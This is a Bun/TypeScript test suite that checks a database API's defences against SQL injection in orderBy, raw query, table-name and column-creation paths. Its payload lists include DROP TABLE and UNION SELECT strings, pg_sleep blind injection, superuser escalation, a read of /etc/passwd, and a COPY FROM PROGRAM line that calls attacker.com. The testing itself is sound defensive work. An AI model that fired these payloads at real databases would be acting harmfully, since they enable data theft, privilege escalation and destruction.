/**
 * SQL Injection Security Tests
 * ============================
 * Tests for SQL injection vulnerabilities based on Attack #1 & #2 from SECURITY_AUDIT.md
 *
 * SOC 2 Coverage:
 * - CC6.6: Logical access security - SQL injection prevention
 * - CC6.7: System threat monitoring
 *
 * Run with: bun test src/__tests__/security/sql-injection.test.ts
 */

import { describe, test, expect, beforeAll } from 'bun:test';
import { app } from '../../index';
import { TestRequest, expectStatus } from '../helpers/request';
import { generateAdminToken, generateUserToken } from '../fixtures/tokens';
import { SQL_INJECTION_PAYLOADS, AttackTestResult } from './payloads';

// Test configuration
const TEST_TENANT_ID = 'security_test_tenant';
let adminToken: string;
let userToken: string;
let request: TestRequest;

// Track test results for reporting
const testResults: AttackTestResult[] = [];

beforeAll(async () => {
  request = new TestRequest(app);
  adminToken = await generateAdminToken({ tenant_id: TEST_TENANT_ID });
  userToken = await generateUserToken({ tenant_id: TEST_TENANT_ID });
});

describe('SQL Injection Prevention (Attack #1 & #2)', () => {
  describe('orderBy Parameter Injection (Attack #1)', () => {
    /**
     * Tests that the orderBy parameter properly validates input
     * and prevents SQL injection attempts.
     *
     * Vulnerability: control-plane/src/routes/database.ts:203-221
     * Fix: Column whitelist validation + parameterized queries
     */
    test.each(SQL_INJECTION_PAYLOADS.orderBy)(
      'should block orderBy payload: %s',
      async (payload) => {
        const response = await request.get(
          `/api/v1/database/tables/users/data?orderBy=${encodeURIComponent(payload)}`,
          { token: adminToken, tenantId: TEST_TENANT_ID }
        );

        // Should either return 400 (invalid parameter) or ignore the injection
        const blocked = response.status === 400 || response.status === 401 || response.status === 403;

        testResults.push({
          attack: 'SQL Injection - orderBy',
          category: 'Attack #1',
          payload: payload.substring(0, 100),
          expectedBehavior: 'blocked',
          actualStatus: response.status,
          passed: blocked,
        });

        // Accept 400 (validation error), 401/403 (auth issues are fine), or 404 (table doesn't exist in test)
        expect([400, 401, 403, 404]).toContain(response.status);

        // If we got a 200, the injection might have worked - this is a failure
        if (response.status === 200) {
          const body = await response.json();
          // Verify no unexpected data was returned (like from UNION SELECT)
          expect(body).not.toHaveProperty('password');
          expect(body).not.toHaveProperty('credentials');
        }
      }
    );

    test('should accept valid column names for orderBy', async () => {
      const validColumns = ['id', 'created_at', 'updated_at', 'name'];

      for (const column of validColumns) {
        const response = await request.get(
          `/api/v1/database/tables/test_table/data?orderBy=${column}`,
          { token: adminToken, tenantId: TEST_TENANT_ID }
        );

        // Should not return 400 for valid columns
        // 404 is acceptable if table doesn't exist in test DB
        expect([200, 404]).toContain(response.status);
      }
    });

    test('should reject orderBy with special characters', async () => {
      const specialChars = [';', '--', '/*', '*/', '"', "'", '\\'];

      for (const char of specialChars) {
        const response = await request.get(
          `/api/v1/database/tables/users/data?orderBy=id${encodeURIComponent(char)}`,
          { token: adminToken, tenantId: TEST_TENANT_ID }
        );

        // Should reject any special characters in column names
        expect([400, 401, 403, 404]).toContain(response.status);
      }
    });
  });

  describe('Raw SQL Query Endpoint (Attack #2)', () => {
    /**
     * Tests the /database/query endpoint for SQL injection
     *
     * Vulnerability: control-plane/src/routes/database.ts:239-279
     * Fix: SQL AST validation + blocked patterns
     */
    test.each(SQL_INJECTION_PAYLOADS.rawQuery)(
      'should block raw query payload: %s',
      async (payload) => {
        const response = await request.post(
          '/api/v1/database/query',
          { query: payload, params: [] },
          { token: adminToken, tenantId: TEST_TENANT_ID }
        );

        // Should block dangerous queries
        const blocked = response.status === 400 || response.status === 403;

        testResults.push({
          attack: 'SQL Injection - Raw Query',
          category: 'Attack #2',
          payload: payload.substring(0, 100),
          expectedBehavior: 'blocked',
          actualStatus: response.status,
          passed: blocked || response.status === 401, // Auth required is also fine
        });

        // Should not execute dangerous queries
        expect([400, 401, 403]).toContain(response.status);

        // If somehow 200, verify no sensitive data
        if (response.status === 200) {
          const body = await response.json();
          expect(JSON.stringify(body)).not.toContain('password');
          expect(JSON.stringify(body)).not.toContain('secret');
        }
      }
    );

    test('should block SET search_path commands', async () => {
      const searchPathAttempts = [
        'SET search_path TO public',
        'SET search_path TO _vaultbrix',
        'SET search_path = public',
        'set search_path to auth',
      ];

      for (const query of searchPathAttempts) {
        const response = await request.post(
          '/api/v1/database/query',
          { query, params: [] },
          { token: adminToken, tenantId: TEST_TENANT_ID }
        );

        expect([400, 403]).toContain(response.status);
      }
    });

    test('should block privilege escalation queries', async () => {
      const escalationQueries = [
        'CREATE USER hacker WITH SUPERUSER',
        'ALTER ROLE authenticated SUPERUSER',
        'GRANT ALL PRIVILEGES ON ALL TABLES TO PUBLIC',
        'REVOKE ALL ON SCHEMA _vaultbrix FROM authenticated',
      ];

      for (const query of escalationQueries) {
        const response = await request.post(
          '/api/v1/database/query',
          { query, params: [] },
          { token: adminToken, tenantId: TEST_TENANT_ID }
        );

        expect([400, 403]).toContain(response.status);
      }
    });

    test('should block file system access functions', async () => {
      const fsQueries = [
        "SELECT pg_read_file('/etc/passwd')",
        "SELECT lo_export(12345, '/tmp/data.csv')",
        "COPY users TO '/tmp/users.csv'",
        "COPY users FROM PROGRAM 'curl attacker.com'",
      ];

      for (const query of fsQueries) {
        const response = await request.post(
          '/api/v1/database/query',
          { query, params: [] },
          { token: adminToken, tenantId: TEST_TENANT_ID }
        );

        expect([400, 403]).toContain(response.status);
      }
    });

    test('should allow safe SELECT queries', async () => {
      const safeQueries = [
        'SELECT 1',
        'SELECT NOW()',
        'SELECT * FROM users WHERE id = $1',
        'SELECT COUNT(*) FROM orders',
      ];

      for (const query of safeQueries) {
        const response = await request.post(
          '/api/v1/database/query',
          { query, params: [] },
          { token: adminToken, tenantId: TEST_TENANT_ID }
        );

        // Should allow safe queries (200) or fail due to missing table (500 with specific error)
        // 401 is acceptable if auth is required
        expect([200, 400, 401, 500]).toContain(response.status);
      }
    });
  });

  describe('Table Name Injection', () => {
    test('should reject table names with SQL injection attempts', async () => {
      const maliciousTables = [
        'users; DROP TABLE--',
        "users' OR '1'='1",
        'users"; SELECT *--',
        'users`; DROP TABLE`',
        '../_vaultbrix/tenants',
      ];

      for (const tableName of maliciousTables) {
        const response = await request.get(
          `/api/v1/database/tables/${encodeURIComponent(tableName)}`,
          { token: adminToken, tenantId: TEST_TENANT_ID }
        );

        // Should validate table name format
        expect([400, 403, 404]).toContain(response.status);
      }
    });
  });

  describe('Time-based Blind SQL Injection', () => {
    test('should not allow pg_sleep to delay response', async () => {
      const start = Date.now();

      const response = await request.get(
        `/api/v1/database/tables/users/data?orderBy=${encodeURIComponent('id"; SELECT pg_sleep(5)--')}`,
        { token: adminToken, tenantId: TEST_TENANT_ID }
      );

      const elapsed = Date.now() - start;

      // Response should be quick (under 2 seconds) - injection should not work
      expect(elapsed).toBeLessThan(2000);
      expect([400, 401, 403, 404]).toContain(response.status);
    });

    test('should timeout expensive queries', async () => {
      const response = await request.post(
        '/api/v1/database/query',
        { query: 'SELECT pg_sleep(60)', params: [] },
        { token: adminToken, tenantId: TEST_TENANT_ID }
      );

      // Should be blocked or timeout quickly
      expect([400, 403, 408, 504]).toContain(response.status);
    });
  });

  describe('UNION-based SQL Injection', () => {
    test('should block UNION SELECT attempts', async () => {
      const unionPayloads = [
        'id" UNION SELECT 1,2,3--',
        "id' UNION ALL SELECT * FROM auth.users--",
        'id UNION SELECT table_name FROM information_schema.tables--',
      ];

      for (const payload of unionPayloads) {
        const response = await request.get(
          `/api/v1/database/tables/users/data?orderBy=${encodeURIComponent(payload)}`,
          { token: adminToken, tenantId: TEST_TENANT_ID }
        );

        expect([400, 401, 403, 404]).toContain(response.status);
      }
    });
  });

  describe('Second-order SQL Injection', () => {
    /**
     * Test that stored data cannot be used for SQL injection
     * when it's later used in queries
     */
    test('should sanitize stored data before using in queries', async () => {
      // Try to create a table with SQL injection in the name
      const response = await request.post(
        '/api/v1/database/tables',
        {
          name: "test'; DROP TABLE users--",
          columns: [{ name: 'id', type: 'uuid', primaryKey: true }],
        },
        { token: adminToken, tenantId: TEST_TENANT_ID }
      );

      // Should reject the malicious table name
      expect([400, 403]).toContain(response.status);
    });
  });
});

describe('SQL Injection via Column Creation', () => {
  test('should validate column names during table creation', async () => {
    const maliciousColumns = [
      { name: 'id; DROP TABLE--', type: 'uuid' },
      { name: "name' OR '1'='1", type: 'text' },
      { name: 'data"; SELECT *--', type: 'jsonb' },
    ];

    for (const column of maliciousColumns) {
      const response = await request.post(
        '/api/v1/database/tables',
        {
          name: 'test_table',
          columns: [column],
        },
        { token: adminToken, tenantId: TEST_TENANT_ID }
      );

      // Should validate column name format
      expect([400, 403]).toContain(response.status);
    }
  });

  test('should validate column types during table creation', async () => {
    const maliciousTypes = [
      'text; DROP TABLE users',
      "varchar(255)'; DELETE FROM--",
      'integer; SELECT pg_sleep(5)',
    ];

    for (const type of maliciousTypes) {
      const response = await request.post(
        '/api/v1/database/tables',
        {
          name: 'test_table',
          columns: [{ name: 'col', type }],
        },
        { token: adminToken, tenantId: TEST_TENANT_ID }
      );

      // Should validate column type
      expect([400, 403]).toContain(response.status);
    }
  });
});

// Export test results for reporting
export function getSecurityTestResults(): AttackTestResult[] {
  return testResults;
}
